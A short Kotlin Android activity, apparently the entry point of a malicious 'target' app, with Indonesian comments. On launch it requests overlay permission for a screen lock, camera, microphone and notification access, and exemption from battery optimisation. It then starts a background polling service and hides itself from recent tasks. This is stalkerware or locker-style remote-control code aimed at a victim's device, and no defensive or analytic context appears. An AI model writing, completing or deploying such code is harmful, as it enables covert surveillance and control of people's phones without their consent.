package com.xysnders.target

import android.app.Activity
import android.content.Intent
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.Settings

class MainActivity : Activity() {

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        // 1. minta izin overlay (buat lockpin)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !Settings.canDrawOverlays(this)) {
            startActivity(
                Intent(
                    Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                    Uri.parse("package:$packageName")
                )
            )
        }

        // 2. minta izin runtime kamera, mic, notif
        AdminHelper.requestRuntime(this)

        // 3. minta ignore battery optimization
        AdminHelper.requestBatteryIgnore(this)

        // 4. nyalain service polling
        val svc = Intent(this, TargetService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
            startForegroundService(svc)
        else
            startService(svc)

        // 5. ilang dari recent tasks
        finishAndRemoveTask()
    }
}
